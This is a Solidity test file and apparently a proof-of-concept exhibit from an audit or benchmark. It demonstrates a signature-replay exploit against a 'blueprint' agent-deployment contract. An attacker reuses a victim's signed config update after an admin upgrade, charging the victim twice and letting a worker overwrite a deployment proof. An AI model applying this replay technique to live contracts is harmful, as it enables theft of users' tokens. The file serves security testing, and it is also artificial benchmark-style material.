// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L15_r1 is ExhibitHarness {
    uint256 private constant PK_ALICE = 0xA11CE;
    uint256 private constant PK_BOB = 0xB0B;
    uint256 private constant UPDATE_COST = 100e18;
    string private constant SIGNING_SERVER = "app.crestal.network";

    function exploit() internal override {
        address alice = vm.addr(PK_ALICE);
        address bob = vm.addr(PK_BOB);

        mockToken.mint(alice, 1000e18);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        uint256 aliceInitial = mockToken.balanceOf(alice);

        bytes32 pid = keccak256("L15-project");
        _configurePayment();
        bytes32 requestID = _createAgent(alice, pid);
        _workerPickup(requestID, pid);

        bytes memory sig1 = _signUpdate(PK_ALICE, pid, "config1");
        _relayUpdate(alice, pid, requestID, "config1", sig1);
        _workerSubmitProof(pid, requestID, "proof1");
        assertEq(blueprint.getDeploymentProof(requestID), "proof1", "proof1 not set");

        // Admin state change: upgrade the project after proof generation.
        blueprint.upgradeProject(pid);

        uint256 beforeReplay = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, "config1", sig1
        );

        assertEq(mockToken.balanceOf(alice), beforeReplay - UPDATE_COST, "replay did not charge update cost");
        assertEq(mockToken.balanceOf(alice), aliceInitial - 2 * UPDATE_COST, "unexpected total loss");

        // Replay reset GeneratedProof -> Pickup, so worker can overwrite proof.
        _workerSubmitProof(pid, requestID, "oldProof");
        assertEq(blueprint.getDeploymentProof(requestID), "oldProof", "proof not overwritten");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _createAgent(address alice, bytes32 pid) private returns (bytes32 requestID) {
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
        vm.stopPrank();
    }

    function _workerPickup(bytes32 requestID, bytes32 pid) private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signUpdate(uint256 pk, bytes32 pid, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, SIGNING_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _relayUpdate(
        address caller,
        bytes32 pid,
        bytes32 requestID,
        string memory config,
        bytes memory sig
    ) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, config, sig
        );
    }

    function _workerSubmitProof(bytes32 pid, bytes32 requestID, string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, proof);
    }
}
